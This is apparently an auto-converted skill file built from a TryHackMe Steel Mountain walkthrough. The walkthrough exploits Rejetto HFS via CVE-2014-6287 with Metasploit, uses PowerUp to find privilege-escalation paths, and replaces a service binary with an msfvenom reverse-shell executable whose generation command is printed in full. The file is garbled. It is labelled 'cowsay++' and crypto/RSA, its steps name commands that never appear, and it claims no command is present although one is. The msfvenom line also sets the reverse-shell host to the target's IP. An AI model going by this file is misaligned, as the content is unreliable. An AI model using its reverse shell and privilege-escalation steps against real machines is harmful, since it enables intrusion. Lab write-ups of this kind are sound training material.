---
id: challenge-cowsay-e6ebb5
name: cowsay++
description: In this room you will enumerate a Windows machine, gain initial access with Metasploit, use Powershell to further enumerate the machine and escalate your privileges to Administrator. If you don't have the right security tools and environment, deploy your own Kali Linux machine and control it in your browser, with our Kali Room. Please note that this machine does not respond to ping (ICMP) and may take a few minutes to boot up. ┌──(kali㉿kali)-[~/Downloads/steel_mountain] └─$ ls BillHarper.png HVTz2Ca.png ┌──(kali㉿kali)-[~/Downloads/steel_mountain] └─$ rustscan -a {target_ip} --ulimit 5000 -b 65
category: crypto
triggers: [cowsay++, rsa, unknown]
tools: [nmap, wget, netcat, file, radare2]
artifacts: [.png]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-ca137ecf8118
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# cowsay++

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-ca137ecf8118.json` (`TECH-C91BC56D4D9E5A66`)
**Source validation:** `imported`

## When to use

- cowsay++
- rsa
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output. Documented artifact: Who is the employee of the month? (Reverse image search) *Bill Harper* ### Initial Access Now you have deployed the machine, lets get an initial shell!

### 2. Documented command 2

Run the documented command 2 and inspect its output. Documented artifact: Scan the machine with nmap. What is the other port running a web server on? *8080* Take a look at the other web server. What file server is running? *Rejetto Http File Server* (after pressing Server information HttpFileServer 2.3 Server time: 8/25/2022 10:45:07 AM Server uptime: 00:11:39 so the url is http://www.rejetto.com/hfs/ and hfs means Http File Server) What is the CVE number to exploit this file server? *2014-6287 * (explot-db -> https://www.exploit-db.com/exploits/39161)

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: Use Metasploit to get an initial shell. What is the user flag? *<REDACTED_HASH>* ### Privilege Escalation Now that you have an initial shell on this Windows machine as Bill, we can further enumerate the machine and escalate our privileges to root! Answer the questions below To enumerate this machine, we will use a powershell script called PowerUp, that's purpose is to evaluate a Windows machine and determine any abnormalities - "PowerUp aims to be a clearinghouse of common Windows privilege escalation vectors that rely on misconfigurations." You can download the script [here](https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1). Now you can use the upload command in Metasploit to upload the script

### 4. Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** To execute this using Meterpreter, I will type load powershell into meterpreter. Then I will enter powershell by entering powershell_shell:

### 5. Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** Take close attention to the CanRestart option that is set to true. What is the name of the service which shows up as an unquoted service path vulnerability? *AdvancedSystemCareService9*

### 6. Documented command 6

Run the documented command 6 and inspect its output. Documented artifact: The CanRestart option being true, allows us to restart a service on the system, the directory to the application is also write-able. This means we can replace the legitimate application with our malicious one, restart the service, which will run our infected program! Use msfvenom to generate a reverse shell as an Windows executable. msfvenom -p windows/shell_reverse_tcp LHOST={target_ip} LPORT=4443 -e x86/shikata_ga_nai -f exe-service -o Advanced.exe Upload your binary and replace the legitimate one. Then restart the program to get a shell as root. Note: The service showed up as being unquoted (and could be exploited using this technique), however, in this case we have exploited weak file permissions on the service files instead. *No answer needed*

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
